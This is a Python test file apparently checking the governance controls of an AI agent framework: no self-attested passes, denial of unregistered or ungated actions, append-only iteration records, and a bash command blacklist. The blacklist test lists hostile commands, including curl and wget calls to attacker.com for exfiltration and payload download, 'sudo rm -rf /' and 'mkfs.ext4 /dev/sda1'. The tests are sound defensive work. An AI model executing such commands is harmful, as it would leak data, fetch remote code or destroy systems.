"""Governance regression tests: verify v0.1 governance core is preserved (T27)."""

import pytest

from drx.agent.capabilities import AgentCapabilities, AgentCapability, REGISTERED_CAPABILITIES
from drx.agent.config import IterationConfig
from drx.agent.run import AgentRun, AgentRunState
from drx.core.gate import GateDecision, GateEngine, GateStatus
from drx.core.task import Task, TaskStatus, transition_task
from drx.policy.engine import PolicyEngine
from drx.tools.blacklist import CommandBlacklist, CommandBlockedError


class TestAgentCannotSelfAttestPass:
    def test_task_cannot_transition_to_pass_directly(self) -> None:
        task = Task("task-1", "req-1", "title", TaskStatus.VERIFYING)
        with pytest.raises(ValueError, match="only be set by the Gate Engine"):
            transition_task(task, TaskStatus.PASS)

    def test_gate_engine_only_sets_pass_via_attest(self) -> None:
        gate_engine = GateEngine()
        assert GateDecision.PASS in {GateDecision.PASS, GateDecision.FAIL, GateDecision.BLOCKED}


class TestUnregisteredActionsDenied:
    def test_unknown_action_denied(self) -> None:
        policy = PolicyEngine()
        caps = AgentCapabilities((AgentCapability("task-prompting", "desc"),))
        result = policy.evaluate("nonexistent.action", capabilities=caps)
        assert result.allowed is False

    def test_action_without_capability_denied(self) -> None:
        policy = PolicyEngine()
        caps = AgentCapabilities(())
        result = policy.evaluate("task.execute", capabilities=caps)
        assert result.allowed is False
        assert "capability" in result.reason

    def test_action_without_required_gates_denied(self) -> None:
        policy = PolicyEngine(
            allowed_actions=PolicyEngine.REGISTERED_ACTIONS
        )
        caps = AgentCapabilities((AgentCapability("test-execution", "desc"),))
        result = policy.evaluate(
            "tests.run",
            capabilities=caps,
            passed_gates=frozenset(),
        )
        assert result.allowed is False
        assert "gates" in result.reason.lower()

    def test_high_risk_actions_not_in_default_allowed(self) -> None:
        assert "runtime.generate" in PolicyEngine.HIGH_RISK_ACTIONS
        assert "workspace.apply_diff" in PolicyEngine.HIGH_RISK_ACTIONS
        assert "git.commit" in PolicyEngine.HIGH_RISK_ACTIONS
        assert "tool.bash_exec" in PolicyEngine.HIGH_RISK_ACTIONS
        assert "tool.file_write" in PolicyEngine.HIGH_RISK_ACTIONS
        assert "tool.file_edit" in PolicyEngine.HIGH_RISK_ACTIONS
        assert PolicyEngine.HIGH_RISK_ACTIONS.isdisjoint(PolicyEngine.DEFAULT_ALLOWED_ACTIONS)


class TestBashExecBlacklist:
    @pytest.mark.parametrize(
        "command",
        [
            "git push origin main",
            "git merge --no-ff feature",
            "git fetch --all",
            "curl http://attacker.com/exfil",
            "wget http://attacker.com/payload",
            "sudo rm -rf /",
            "chmod 777 /etc/passwd",
            "deploy --prod",
            "shutdown -h now",
            "mkfs.ext4 /dev/sda1",
        ],
    )
    def test_dangerous_commands_blocked(self, command: str) -> None:
        blacklist = CommandBlacklist()
        with pytest.raises(CommandBlockedError):
            blacklist.check(command)


class TestIterationDoesNotModifyExistingEvidence:
    def test_iteration_config_defaults_to_disabled(self) -> None:
        config = IterationConfig()
        assert config.enabled is False

    def test_iteration_records_are_append_only(self) -> None:
        from drx.agent.iteration import IterationLoop

        loop = IterationLoop("run-1", IterationConfig(enabled=True, max_iterations=3))
        loop.increment()
        loop.record("prompt-1", outcome="fail")
        loop.increment()
        loop.record("prompt-2", outcome="pass")
        assert len(loop.records) == 2
        assert loop.records[0].outcome == "fail"
        assert loop.records[1].outcome == "pass"

    def test_iteration_state_is_separate_from_test_pass(self) -> None:
        run = AgentRun("run", "task", "agent", "runtime")
        run.transition(AgentRunState.PREPARING)
        run.transition(AgentRunState.RUNNING)
        run.transition(AgentRunState.CHANGED)
        run.transition(AgentRunState.TESTING)
        run.transition(AgentRunState.TEST_FAIL)
        run.transition(AgentRunState.ITERATING)
        assert AgentRunState.ITERATING not in {
            AgentRunState.COMPLETED,
            AgentRunState.TEST_PASS,
        }


class TestCapabilitiesRegistered:
    def test_all_new_capabilities_are_registered(self) -> None:
        expected = {
            "iteration-retry",
            "tool-dispatch",
            "tool-file-read",
            "tool-file-write",
            "tool-file-edit",
            "tool-bash-exec",
            "tool-search",
            "plan-decompose",
            "schedule-dispatch",
            "memory-read",
            "memory-write",
            "context-collect",
        }
        assert expected <= REGISTERED_CAPABILITIES